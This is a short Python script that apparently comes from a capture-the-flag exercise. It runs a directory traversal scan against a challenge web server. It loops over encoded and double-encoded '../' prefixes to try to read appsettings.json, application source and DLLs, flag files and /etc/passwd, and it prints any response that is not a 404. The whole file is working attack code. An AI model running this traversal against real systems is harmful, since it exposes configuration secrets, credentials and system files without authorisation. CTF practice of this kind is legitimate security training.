#!/usr/bin/env python3
from urllib.request import Request, urlopen
from urllib.error import HTTPError, URLError

BASE = "http://cfddacd1a5e84b70b8b04d12aebd44290.chal2.teagod.tech:8002/"
TARGETS = [
    "appsettings.json", "Program.cs", "Login_page.dll", "Login_page.deps.json",
    "flag.txt", "flag", "etc/passwd",
]
PREFIXES = [
    "css/../",
    "css/%2e%2e/",
    "css/%2e%2e%2f",
    "css..%2f",
    "css/%252e%252e%252f",
    "css/.%2e/",
    "css/%2e./",
]


def get(path):
    url = BASE + path
    req = Request(url, headers={"User-Agent": "codex-ctf-static-traversal/1.0"})
    try:
        with urlopen(req, timeout=6) as resp:
            return resp.status, dict(resp.headers), resp.read(200_000)
    except HTTPError as e:
        return e.code, dict(e.headers), e.read(100_000)
    except URLError as e:
        return "ERR", {}, str(e).encode()


def main():
    for prefix in PREFIXES:
        for target in TARGETS:
            path = prefix + target
            status, headers, body = get(path)
            if status != 404 or len(body) > 0:
                text = body[:220].decode("utf-8", "replace").replace("\n", "\\n")
                print(f"/{path:45s} status={status} len={len(body)} ctype={headers.get('Content-Type','')!r} body={text}")


if __name__ == "__main__":
    main()
